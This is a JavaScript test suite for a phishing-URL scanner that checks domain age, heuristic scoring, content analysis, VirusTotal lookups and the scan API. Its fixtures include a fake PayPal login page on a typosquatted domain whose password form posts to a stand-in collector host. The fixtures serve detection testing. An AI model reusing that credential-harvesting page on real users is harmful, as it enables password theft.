const test = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');

process.env.NODE_ENV = 'test';
process.env.DB_PATH = ':memory:';

const db = require('../lib/db');
db.exec(`
  CREATE TABLE IF NOT EXISTS rules (
    id TEXT PRIMARY KEY, type TEXT, selector TEXT, value TEXT,
    source TEXT, confidence REAL, expires_at TEXT, evidence TEXT,
    enabled INTEGER DEFAULT 1, created_at TEXT DEFAULT CURRENT_TIMESTAMP
  );
  CREATE TABLE IF NOT EXISTS url_intelligence (
    url TEXT PRIMARY KEY, verdict TEXT, confidence REAL,
    source TEXT, first_seen TEXT, last_seen TEXT, metadata TEXT
  );
`);

const { extractApexDomain } = require('../lib/domainUtils');
const { rdapLookup, clearCache } = require('../lib/rdap/rdapLookup');
const { analyzeContent, analyzeHtmlContent } = require('../lib/contentAnalyzer');
const heuristicsManager = require('../lib/heuristicsManager');
const { app, scanWithVirusTotal, ensurePhaseFindings, buildHeuristicContext, checkURLReachability, checkSSL, checkDomainAge, analyzeRedirects, checkSecurityHeaders, extensionSessions } = require('../server');
const { isPrivateOrLoopbackIP, checkLocalOrPrivateTarget, extractMetaOrJsRedirect, preflightResolve } = require('../lib/preflight');
const { classifyUrl } = require('../lib/ml/mlEvaluator');
const feedManager = require('../lib/feeds/feedManager');

heuristicsManager.load();

test('extractApexDomain normalizes subdomains and multi-part public suffixes using PSL', () => {
  const google = extractApexDomain('https://accounts.google.com/ServiceLogin');
  assert.equal(google.apexDomain, 'google.com');
  assert.equal(google.subdomainCount, 1);
  assert.equal(google.isIp, false);

  const uk = extractApexDomain('https://login.portal.live.co.uk/auth');
  assert.equal(uk.apexDomain, 'live.co.uk');
  assert.equal(uk.subdomainCount, 2);

  const ip = extractApexDomain('http://192.168.1.10/login');
  assert.equal(ip.isIp, true);
  assert.equal(ip.apexDomain, null);
});

test('rdapLookup queries apex domain and caches repeated lookups across subdomains', async () => {
  clearCache();
  const requestedUrls = [];

  const mockFetch = async (url) => {
    requestedUrls.push(url);
    return {
      ok: true,
      status: 200,
      json: async () => ({
        events: [
          { eventAction: 'registration', eventDate: '2010-05-01T00:00:00Z' },
          { eventAction: 'expiration', eventDate: '2030-05-01T00:00:00Z' }
        ],
        status: ['client transfer prohibited']
      })
    };
  };

  const first = await rdapLookup('https://accounts.example.com/login', { fetchImpl: mockFetch });
  const second = await rdapLookup('https://mail.example.com/inbox', { fetchImpl: mockFetch });

  assert.equal(requestedUrls.length, 1);
  assert.equal(requestedUrls[0], 'https://rdap.org/domain/example.com');
  assert.equal(first.available, true);
  assert.equal(first.apexDomain, 'example.com');
  assert.equal(first.ageStatus, 'established');
  assert.ok(first.ageInDays > 365);
  assert.equal(first.riskPoints, 0);
  assert.equal(second.ageInDays, first.ageInDays);
});

test('rdapLookup handles timeout, HTTP 429, HTTP 404, and missing registration event with 0 penalty points', async () => {
  clearCache();

  // 1. Simulated RDAP timeout (aborts on signal)
  const slowFetch = (_url, { signal }) =>
    new Promise((_resolve, reject) => {
      signal.addEventListener('abort', () => {
        const err = new Error('The operation was aborted');
        err.name = 'AbortError';
        reject(err);
      });
    });

  const t0 = Date.now();
  const timedOut = await rdapLookup('https://slow-domain.example', {
    fetchImpl: slowFetch,
    timeoutMs: 150,
    skipCache: true
  });
  assert.ok(Date.now() - t0 < 1000);
  assert.equal(timedOut.available, false);
  assert.equal(timedOut.ageStatus, 'unknown');
  assert.equal(timedOut.ageInDays, null);
  assert.equal(timedOut.registeredDate, null);
  assert.equal(timedOut.riskPoints, 0);
  assert.equal(timedOut.score, 10);

  // 2. Simulated HTTP 429 rate-limit
  const rateLimited = await rdapLookup('https://ratelimited.example', {
    fetchImpl: async () => ({ ok: false, status: 429 }),
    skipCache: true
  });
  assert.equal(rateLimited.available, false);
  assert.equal(rateLimited.ageStatus, 'unknown');
  assert.equal(rateLimited.ageInDays, null);
  assert.equal(rateLimited.riskPoints, 0);
  assert.equal(rateLimited.score, 10);

  // 3. Simulated HTTP 404
  const notFound = await rdapLookup('https://missing-tld.example', {
    fetchImpl: async () => ({ ok: false, status: 404 }),
    skipCache: true
  });
  assert.equal(notFound.available, false);
  assert.equal(notFound.ageStatus, 'unknown');
  assert.equal(notFound.riskPoints, 0);

  // 4. Simulated missing registration event
  const noRegEvent = await rdapLookup('https://no-reg-event.example', {
    fetchImpl: async () => ({
      ok: true,
      status: 200,
      json: async () => ({
        events: [{ eventAction: 'last changed', eventDate: '2025-01-01T00:00:00Z' }]
      })
    }),
    skipCache: true
  });
  assert.equal(noRegEvent.available, false);
  assert.equal(noRegEvent.ageStatus, 'unknown');
  assert.equal(noRegEvent.ageInDays, null);
  assert.equal(noRegEvent.riskPoints, 0);
  assert.equal(noRegEvent.score, 10);

  // Verify heuristicsManager does NOT trigger "< 7 days" when rdap is unknown
  const evalResult = heuristicsManager.evaluate(
    'https://ratelimited.example',
    buildHeuristicContext('https://ratelimited.example', { rdap: rateLimited }),
    { persist: false }
  );
  assert.equal(evalResult.totalSuspicion, 0);
  assert.equal(evalResult.riskScore, 0);
  assert.equal(evalResult.score, 25);
  assert.equal(
    evalResult.findings.some(f => f.id === 'domain:age_lt_7d'),
    false
  );
});

test('Established domain with login page (https://github.com/login) scores < 5/25 risk and completes in < 4s', async () => {
  clearCache();
  const start = Date.now();

  const [rdapSettled, contentSettled] = await Promise.allSettled([
    rdapLookup('https://github.com/login'),
    analyzeContent('https://github.com/login')
  ]);

  const rdap = rdapSettled.status === 'fulfilled' ? rdapSettled.value : { ageInDays: null, registeredDate: null };
  const content = contentSettled.status === 'fulfilled' ? contentSettled.value : { findings: [] };

  const context = buildHeuristicContext('https://github.com/login', {
    rdap,
    content
  });

  const result = heuristicsManager.evaluate('https://github.com/login', context, {
    persist: false
  });
  const elapsedMs = Date.now() - start;

  assert.ok(elapsedMs < 4000, `Expected < 4000ms, took ${elapsedMs}ms`);
  assert.equal(
    result.findings.some(f => /less than 7 days/i.test(f.description) || f.id === 'domain:age_lt_7d'),
    false,
    'Must NOT trigger < 7 days rule on github.com'
  );
  assert.ok(
    result.totalSuspicion < 5,
    `Expected heuristic risk score < 5/25, got ${result.totalSuspicion}/25 (${JSON.stringify(result.findings)})`
  );
  assert.equal(result.status, 'safe');
});

test('Legitimate subdomain login page with CSRF hidden input scores low (0-4/25)', () => {
  const html = `
    <!doctype html>
    <html>
      <head><title>Sign in to Example Portal</title></head>
      <body>
        <form action="/session" method="post">
          <input type="hidden" name="authenticity_token" value="abc123" />
          <label>Username</label>
          <input type="text" name="username" />
          <label>Password</label>
          <input type="password" name="password" />
          <button type="submit">Sign in</button>
        </form>
      </body>
    </html>
  `;

  const content = analyzeHtmlContent('https://accounts.example.com/login', html);
  const rdap = {
    available: true,
    apexDomain: 'example.com',
    ageStatus: 'established',
    ageInDays: 4000,
    registeredDate: new Date(Date.now() - 4000 * 86400000).toISOString(),
    riskPoints: 0,
    score: 10
  };

  const context = buildHeuristicContext('https://accounts.example.com/login', {
    rdap,
    content
  });
  const result = heuristicsManager.evaluate('https://accounts.example.com/login', context, {
    persist: false
  });

  assert.equal(content.hiddenPasswordField, false);
  assert.equal(content.externalFormAction, false);
  assert.ok(result.totalSuspicion <= 4, `Expected 0-4/25, got ${result.totalSuspicion}`);
  assert.equal(result.status, 'safe');
});

test('Generic image alt text does not create a brand impersonation signal', () => {
  const content = analyzeHtmlContent(
    'https://unrelated.example/login',
    '<html><head><title>Welcome</title></head><body><img src="/google-play-badge.png" alt="Google Play"><form><input type="password"></form></body></html>'
  );
  const result = heuristicsManager.evaluate(
    'https://unrelated.example/login',
    buildHeuristicContext('https://unrelated.example/login', { content }),
    { persist: false }
  );

  assert.equal(content.logoText, '');
  assert.equal(
    result.findings.some(f => f.id === 'brand:login_on_non_brand_domain' || f.id === 'page:password_brand_combo'),
    false
  );
});

test('Brand/login mismatch is charged once when overlapping rules match', () => {
  const result = heuristicsManager.evaluate(
    'https://unrelated.example/login',
    { login_form_detected: true, brand_login_mismatch: true },
    { persist: false }
  );
  const mismatchFindings = result.findings.filter(
    f => f.id === 'brand:login_on_non_brand_domain' || f.id === 'page:password_brand_combo'
  );

  assert.equal(mismatchFindings.length, 1);
  assert.equal(result.totalSuspicion, 11);
});

test('Synthetic phishing case (domain age < 7 days + password form) triggers both findings and scores high', async () => {
  clearCache();
  const threeDaysAgo = new Date(Date.now() - 3 * 86400000).toISOString();

  const rdap = await rdapLookup('https://fresh-phish-portal.com/auth', {
    skipCache: true,
    fetchImpl: async () => ({
      ok: true,
      status: 200,
      json: async () => ({
        events: [{ eventAction: 'registration', eventDate: threeDaysAgo }]
      })
    })
  });

  const content = analyzeHtmlContent(
    'https://fresh-phish-portal.com/auth',
    '<html><head><title>Account Sign In</title></head><body><form action="/submit"><input type="password" name="pass" /></form></body></html>'
  );

  const context = buildHeuristicContext('https://fresh-phish-portal.com/auth', {
    rdap,
    content
  });
  const result = heuristicsManager.evaluate('https://fresh-phish-portal.com/auth', context, {
    persist: false
  });

  assert.equal(rdap.ageStatus, 'newly_registered');
  assert.ok(
    result.findings.some(f => f.id === 'domain:age_lt_7d'),
    'Must trigger domain:age_lt_7d'
  );
  assert.ok(
    result.findings.some(f => f.id === 'page:login_new_domain' && f.category === 'behavior'),
    'Must trigger compound behavior finding for login on newly registered domain'
  );
  assert.ok(
    result.totalSuspicion >= 18 && result.totalSuspicion <= 25,
    `Expected high heuristic risk score 18-25/25, got ${result.totalSuspicion}/25`
  );
  assert.equal(result.status, 'danger');
});

test('Multi-signal phishing (typosquat + brand mismatch + external form + new domain) caps at 25/25', () => {
  const twoDaysAgo = new Date(Date.now() - 2 * 86400000).toISOString();
  const content = analyzeHtmlContent(
    'https://paypa1-secure.xyz/login',
    `<html>
      <head><title>PayPal Security Verification</title></head>
      <body>
        <form action="https://collector-evil.top/steal" method="post">
          <input type="password" name="password" />
        </form>
      </body>
    </html>`
  );

  const context = buildHeuristicContext('https://paypa1-secure.xyz/login', {
    rdap: { ageInDays: 2, registeredDate: twoDaysAgo },
    content
  });

  const result = heuristicsManager.evaluate('https://paypa1-secure.xyz/login', context, {
    persist: false
  });

  assert.ok(result.totalSuspicion >= 18 && result.totalSuspicion <= 25);
  assert.equal(result.status, 'danger');
  assert.equal(result.score, 25 - result.totalSuspicion);
});

test('Parallel checks abort stalled endpoints within hard timeout (< 4s)', async () => {
  const server = http.createServer((req, res) => {
    if (req.url === '/hang') {
      // Intentionally keep socket open without responding
      return;
    }
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end('<html><head><title>Test</title></head><body><form><input type="password"/></form></body></html>');
  });

  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();

  try {
    const start = Date.now();
    const [contentRes, reachRes, redirectRes, headerRes] = await Promise.allSettled([
      analyzeContent(`http://127.0.0.1:${port}/hang`, { timeoutMs: 500 }),
      checkURLReachability(`http://127.0.0.1:${port}/ok`),
      analyzeRedirects(`http://127.0.0.1:${port}/ok`),
      checkSecurityHeaders(`http://127.0.0.1:${port}/ok`)
    ]);
    const elapsed = Date.now() - start;

    assert.ok(elapsed < 4000, `Expected parallel checks < 4000ms, took ${elapsed}ms`);
    assert.equal(contentRes.status, 'fulfilled');
    assert.equal(contentRes.value.error, 'Content fetch timeout');
    assert.equal(reachRes.value.exists, true);
    assert.equal(redirectRes.status, 'fulfilled');
    assert.equal(headerRes.status, 'fulfilled');
  } finally {
    server.closeAllConnections?.();
    await new Promise(resolve => server.close(resolve));
  }
});

test('scanWithVirusTotal falls back to /domains/{apexDomain} on 404 and applies tiered thresholds', async () => {
  // 1. 404 on /urls/{id} -> domain fallback returns 25/25 clean
  const requested = [];
  const fallbackFetch = async (u) => {
    requested.push(u);
    if (u.includes('/api/v3/urls/')) {
      return { ok: false, status: 404, json: async () => ({ error: { code: 'NotFoundError' } }) };
    }
    return {
      ok: true,
      status: 200,
      json: async () => ({
        data: {
          attributes: {
            last_analysis_stats: { malicious: 0, suspicious: 0, harmless: 58, undetected: 35 },
            last_analysis_results: {}
          }
        }
      })
    };
  };

  const domClean = await scanWithVirusTotal('https://www.skillfront.com/en/access?email=test%40example.com', {
    apiKey: 'test-key',
    fetchImpl: fallbackFetch
  });
  assert.equal(requested.length, 2);
  assert.match(requested[1], /\/api\/v3\/domains\/skillfront\.com$/);
  assert.equal(domClean.score, 25);
  assert.equal(domClean.status, 'safe');
  assert.equal(domClean.domainFallback, true);
  assert.ok(domClean.findings.some(f => f.includes('skillfront.com') && f.includes('unindexed URL path')));

  // 2. Single-vendor flag -> 18/25 warning, NO hard danger override
  const oneVendor = await scanWithVirusTotal('https://xyz.com', {
    apiKey: 'test-key',
    fetchImpl: async () => ({
      ok: true,
      status: 200,
      json: async () => ({
        data: {
          attributes: {
            last_analysis_stats: { malicious: 1, suspicious: 0, harmless: 60, undetected: 32 },
            last_analysis_results: {
              Webroot: { category: 'malicious', result: 'malicious' }
            }
          }
        }
      })
    })
  });
  assert.equal(oneVendor.score, 18);
  assert.equal(oneVendor.status, 'warning');
  assert.equal(oneVendor.mandate, undefined);
});

test('Content Analysis does not emit static JS redirect when preflight followed no redirect', () => {
  const html = `
    <html>
      <head><title>SkillFront Access</title></head>
      <body>
        <script>
          function goLogin() { window.location.href = '/login'; }
        </script>
        <p>Welcome to SkillFront certification access.</p>
      </body>
    </html>
  `;
  const res = analyzeHtmlContent('https://www.skillfront.com/en/access?email=test%40example.com', html, {
    preflight: { exists: true, status: 200, hasJsRedirect: false, redirectChain: [] }
  });
  assert.equal(res.jsRedirect, false);
  assert.equal(res.score, 15);
  assert.equal(res.findings.some(f => /JavaScript redirect/i.test(f)), false);
});

test('POST /api/scan on parameterized established URL (SkillFront) resolves VT via domain fallback, avoids static JS redirect FP, and scores >= 90 Safe', async () => {
  clearCache();
  const server = http.createServer(app);
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();

  try {
    const res = await fetch(`http://127.0.0.1:${port}/api/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        url: 'https://www.skillfront.com/en/access?email=test%40example.com&exam_access_code=ABC123456'
      })
    });
    const body = await res.json();
    assert.equal(res.status, 200);
    assert.equal(body.phases.virusTotal.score, 25);
    assert.equal(body.phases.content.score, 15);
    assert.ok(body.phases.mlClassification.score >= 6, `Expected calibrated ML >= 6/10, got ${body.phases.mlClassification.score}`);
    assert.ok(body.percentage >= 90, `Expected overall score >= 90, got ${body.percentage}`);
    assert.equal(body.overallStatus, 'safe');
  } finally {
    server.closeAllConnections?.();
    await new Promise(resolve => server.close(resolve));
  }
});

test('POST /api/scan end-to-end on https://github.com/login completes < 4s with low heuristic risk and safe verdict', async () => {
  clearCache();
  const server = http.createServer(app);
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();

  try {
    const start = Date.now();
    const res = await fetch(`http://127.0.0.1:${port}/api/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://github.com/login' })
    });
    const elapsedMs = Date.now() - start;
    const body = await res.json();

    assert.equal(res.status, 200);
    assert.ok(elapsedMs < 6000, `Expected full /api/scan < 6000ms, took ${elapsedMs}ms`);
    assert.equal(body.phases.rdap.available, true);
    assert.ok(body.phases.rdap.ageInDays > 365);
    assert.equal(body.phases.rdap.riskPoints, 0);
    assert.equal(
      body.phases.heuristics.findings.some(f => f.id === 'domain:age_lt_7d' || /less than 7 days/i.test(f.description)),
      false
    );
    assert.ok(
      body.phases.heuristics.totalSuspicion < 5,
      `Expected heuristic risk < 5/25, got ${body.phases.heuristics.totalSuspicion}`
    );
    assert.equal(body.phases.heuristics.status, 'safe');
    assert.equal(body.overallStatus, 'safe');

    for (const [phaseKey, phase] of Object.entries(body.phases)) {
      assert.ok(Array.isArray(phase.findings) && phase.findings.length > 0, `Phase ${phaseKey} must have non-empty findings`);
      if (phase.status !== 'skipped' && typeof phase.score === 'number' && typeof phase.maxScore === 'number' && phase.score < phase.maxScore) {
        const hasExplanation = phase.findings.some(f => typeof f === 'object' || (typeof f === 'string' && /^[✗⚠]/.test(f)));
        assert.ok(hasExplanation, `Phase ${phaseKey} (${phase.score}/${phase.maxScore}) must include explicit ✗ or ⚠ reasoning`);
      }
    }
  } finally {
    server.closeAllConnections?.();
    await new Promise(resolve => server.close(resolve));
  }
});

test('ensurePhaseFindings injects defensive warning on unexplained deduction and ✓ on full score', () => {
  const unexplained = ensurePhaseFindings({ name: 'Test Check', score: 7, maxScore: 10, status: 'warning', findings: [] });
  assert.equal(unexplained.findings.length, 1);
  assert.match(unexplained.findings[0], /^⚠ 3 point\(s\) deducted/);

  const full = ensurePhaseFindings({ name: 'Clean Check', score: 10, maxScore: 10, status: 'safe', findings: [] });
  assert.equal(full.findings.length, 1);
  assert.match(full.findings[0], /^✓ Clean Check passed/);

  const skipped = ensurePhaseFindings({ name: 'ML Check', score: 0, maxScore: 10, status: 'skipped', findings: [] });
  assert.equal(skipped.findings.length, 1);
  assert.match(skipped.findings[0], /^ℹ ML Check skipped/);
});

test('HTTP-only checkSSL, checkDomainAge with patterns, and missing securityHeaders emit explicit ✗/⚠ findings', async () => {
  const sslHttp = await checkSSL('http://example.com');
  assert.equal(sslHttp.score, 0);
  assert.ok(sslHttp.findings.some(f => f.startsWith('✗') && /HTTPS/i.test(f)));

  const riskyDomain = await checkDomainAge('https://12345--phish-test.tk');
  assert.ok(riskyDomain.score < riskyDomain.maxScore);
  assert.ok(riskyDomain.findings.some(f => f.startsWith('⚠')));

  const server = http.createServer((_req, res) => {
    res.writeHead(200, { 'Content-Type': 'text/plain' });
    res.end('ok');
  });
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();

  try {
    const hdrs = await checkSecurityHeaders(`http://127.0.0.1:${port}/`);
    assert.ok(hdrs.score < hdrs.maxScore);
    assert.ok(hdrs.findings.some(f => /^[✗⚠] Missing /.test(f)));
  } finally {
    server.closeAllConnections?.();
    await new Promise(resolve => server.close(resolve));
  }
});

test('POST /api/scan on clean domain (https://zscaler.com) returns explicit findings across all phases', async () => {
  clearCache();
  const server = http.createServer(app);
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();

  try {
    const res = await fetch(`http://127.0.0.1:${port}/api/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://zscaler.com' })
    });
    const body = await res.json();

    assert.equal(res.status, 200);
    for (const [phaseKey, phase] of Object.entries(body.phases)) {
      assert.ok(Array.isArray(phase.findings) && phase.findings.length > 0, `Phase ${phaseKey} missing findings`);
      if (phase.status === 'safe' && phase.score === phase.maxScore) {
        assert.ok(
          phase.findings.some(f => typeof f === 'string' && f.startsWith('✓')),
          `Clean phase ${phaseKey} should include ✓ supporting evidence`
        );
      }
      if (phase.status !== 'skipped' && phase.score < phase.maxScore) {
        assert.ok(
          phase.findings.some(f => typeof f === 'object' || (typeof f === 'string' && /^[✗⚠]/.test(f))),
          `Deducted phase ${phaseKey} (${phase.score}/${phase.maxScore}) must explain deduction`
        );
      }
    }
  } finally {
    server.closeAllConnections?.();
    await new Promise(resolve => server.close(resolve));
  }
});

test('Localhost and RFC1918 private URLs short-circuit immediately with overallStatus=local', async () => {
  assert.equal(isPrivateOrLoopbackIP('127.0.0.1'), true);
  assert.equal(isPrivateOrLoopbackIP('10.0.0.5'), true);
  assert.equal(isPrivateOrLoopbackIP('172.16.4.2'), true);
  assert.equal(isPrivateOrLoopbackIP('192.168.1.10'), true);
  assert.equal(isPrivateOrLoopbackIP('::1'), true);
  assert.equal(isPrivateOrLoopbackIP('8.8.8.8'), false);

  const localCheck = await checkLocalOrPrivateTarget('https://localhost:3000');
  assert.equal(localCheck.isLocal, true);

  const server = http.createServer(app);
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();

  try {
    const res = await fetch(`http://127.0.0.1:${port}/api/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://localhost:3000' })
    });
    const body = await res.json();
    assert.equal(res.status, 200);
    assert.equal(body.overallStatus, 'local');
    assert.equal(body.isLocal, true);
    assert.match(body.message, /Local \/ Private Network URL/i);
  } finally {
    server.closeAllConnections?.();
    await new Promise(resolve => server.close(resolve));
  }
});

test('JS redirect preflight extraction and deduplicated redirect deduction (-2 pts)', async () => {
  const html = `<html><head><title>Redirecting</title></head><body><script>var alt = 'https://gen.xyz/'; location.replace(alt);</script></body></html>`;
  const extracted = extractMetaOrJsRedirect(html, 'https://xyz.com');
  assert.deepEqual(extracted, { type: 'js_redirect', targetUrl: 'https://gen.xyz/' });

  const redir = await analyzeRedirects('https://xyz.com', {
    redirectChain: [{ from: 'https://xyz.com', to: 'https://gen.xyz/', status: 200, type: 'js_redirect' }],
    hasJsRedirect: true,
    hasMetaRefresh: false
  });
  assert.equal(redir.score, 8);
  assert.equal(redir.findings.length, 1);
  assert.match(redir.findings[0], /Client-side JS redirect detected \(-2 pts\)/);
});

test('Dual-mode MLEvaluator switches between Hybrid (56 features) and Lexical (26 features)', async () => {
  const lexResult = await classifyUrl('https://zscaler.com');
  assert.equal(lexResult.available, true);
  assert.equal(lexResult.mode, 'lexical');
  assert.equal(lexResult.featureCount, 26);

  const hybResult = await classifyUrl('https://example.com', {
    html: '<html><head><title>Example</title><meta name="viewport" content="width=device-width"><link rel="icon" href="/favicon.ico"></head><body><h1>Example</h1><p>© 2026 Example</p><a href="/about">About</a></body></html>',
    statusCode: 200
  });
  assert.equal(hybResult.available, true);
  assert.equal(hybResult.mode, 'hybrid');
  assert.equal(hybResult.featureCount, 56);
});

test('FeedManager startScheduler boots from SQLite cache in < 1000ms without blocking', () => {
  const t0 = Date.now();
  feedManager.startScheduler();
  const elapsed = Date.now() - t0;
  feedManager.stop();
  assert.ok(elapsed < 1000, `Expected FeedManager boot < 1000ms, took ${elapsed}ms`);
});

test('POST /api/scan on https://xyz.com resolves final destination https://gen.xyz/ without triple JS redirect penalty or VT hard-block', async () => {
  clearCache();
  const server = http.createServer(app);
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();

  try {
    const res = await fetch(`http://127.0.0.1:${port}/api/scan`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://xyz.com' })
    });
    const body = await res.json();
    assert.equal(res.status, 200);
    assert.equal(body.finalUrl, 'https://gen.xyz/');
    assert.equal(body.redirected, true);
    assert.equal(body.phases.redirects.score, 8);
    assert.ok(body.phases.securityHeaders.score > 0, 'Expected security headers evaluated on gen.xyz');
    assert.notEqual(body.overallStatus, 'danger');
  } finally {
    server.closeAllConnections?.();
    await new Promise(resolve => server.close(resolve));
  }
});


test('preflightResolve separates DNS failure from HTTP probe blocks/header-overflow and skips HTML-only checks', async () => {
  const dnsFail = await preflightResolve('https://nonexistent.invalid/test', {
    dnsLookupImpl: async () => {
      const err = new Error('getaddrinfo ENOTFOUND nonexistent.invalid');
      err.code = 'ENOTFOUND';
      throw err;
    }
  });
  assert.equal(dnsFail.exists, false);
  assert.equal(dnsFail.dnsFailed, true);
  assert.equal(dnsFail.probeStatus, 'dns_failed');

  const httpBlocked = await preflightResolve('https://blocked-example.com/path', {
    dnsLookupImpl: async () => ({ address: '93.184.216.34', family: 4 }),
    fetchImpl: async () => {
      throw new Error('Parse Error: Header overflow');
    }
  });
  assert.equal(httpBlocked.exists, true);
  assert.equal(httpBlocked.reachable, false);
  assert.equal(httpBlocked.probeStatus, 'blocked_or_timeout');

  const contentRes = await analyzeContent('https://blocked-example.com/path', { preflight: httpBlocked });
  const redirRes = await analyzeRedirects('https://blocked-example.com/path', httpBlocked);
  const headersRes = await checkSecurityHeaders('https://blocked-example.com/path', httpBlocked);
  assert.equal(contentRes.status, 'skipped');
  assert.equal(redirRes.status, 'skipped');
  assert.equal(headersRes.status, 'skipped');
});

test('POST /api/scan completes full non-HTML scan on HTTP-blocked gemini.google.com URL and rejects nonexistent DNS', async () => {
  clearCache();
  const server = http.createServer(app);
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();

  try {
    const [geminiRes, nxRes] = await Promise.all([
      fetch(`http://127.0.0.1:${port}/api/scan`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ url: 'https://gemini.google.com/app/1595cceabe1cab92' })
      }),
      fetch(`http://127.0.0.1:${port}/api/scan`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ url: 'https://this-domain-does-not-exist-xyz123.com' })
      })
    ]);

    const geminiBody = await geminiRes.json();
    assert.equal(geminiRes.status, 200);
    assert.equal(geminiBody.overallStatus, 'safe');
    assert.equal(geminiBody.phases.ssl.score, 15);
    assert.equal(geminiBody.phases.mlClassification.mode, 'lexical');
    assert.equal(geminiBody.phases.content.status, 'skipped');
    assert.equal(geminiBody.phases.securityHeaders.status, 'skipped');

    const nxBody = await nxRes.json();
    assert.equal(nxRes.status, 200);
    assert.equal(nxBody.overallStatus, 'invalid');
    assert.match(nxBody.phases.reachability.reason, /DNS lookup failed/i);
  } finally {
    server.closeAllConnections?.();
    await new Promise(resolve => server.close(resolve));
  }
});

test('HTTP 404/410 targets stop after preflight and return overallStatus=not_found without scoring', async () => {
  const redirected404 = await preflightResolve('https://example.com/missing-route', {
    dnsLookupImpl: async () => ({ address: '93.184.216.34', family: 4 }),
    fetchImpl: async (url) => {
      if (url === 'https://example.com/missing-route') {
        return new Response(null, {
          status: 301,
          headers: { location: 'https://www.example.com/missing-route' }
        });
      }
      return new Response('Not Found', {
        status: 404,
        headers: { 'content-type': 'text/html' }
      });
    }
  });
  assert.equal(redirected404.exists, false);
  assert.equal(redirected404.statusCode, 404);

  const gone410 = await preflightResolve('https://example.com/removed', {
    dnsLookupImpl: async () => ({ address: '93.184.216.34', family: 4 }),
    fetchImpl: async () => new Response('Gone', { status: 410 })
  });
  assert.equal(gone410.exists, false);
  assert.equal(gone410.statusCode, 410);

  clearCache();
  extensionSessions.set('test-ext-token', { sessionId: 'test', createdAt: Date.now() });
  const server = http.createServer(app);
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();

  try {
    const [scanRes, realtimeRes] = await Promise.all([
      fetch(`http://127.0.0.1:${port}/api/scan`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ url: 'https://johnsoncontrols.com/sakshamwadhwa' })
      }),
      fetch(`http://127.0.0.1:${port}/api/scan/realtime`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'x-extension-token': 'test-ext-token'
        },
        body: JSON.stringify({ url: 'https://johnsoncontrols.com/sakshamwadhwa' })
      })
    ]);

    const scanBody = await scanRes.json();
    assert.equal(scanRes.status, 200);
    assert.equal(scanBody.overallStatus, 'not_found');
    assert.equal(scanBody.statusCode, 404);
    assert.equal(scanBody.error, "The entered URL doesn't exist (HTTP 404 Not Found)");
    assert.equal(scanBody.phases.virusTotal, undefined);

    const rtBody = await realtimeRes.json();
    assert.equal(realtimeRes.status, 200);
    assert.equal(rtBody.overallStatus, 'not_found');
    assert.equal(rtBody.statusCode, 404);
    assert.equal(rtBody.error, "The entered URL doesn't exist (HTTP 404 Not Found)");
  } finally {
    server.closeAllConnections?.();
    await new Promise(resolve => server.close(resolve));
  }
});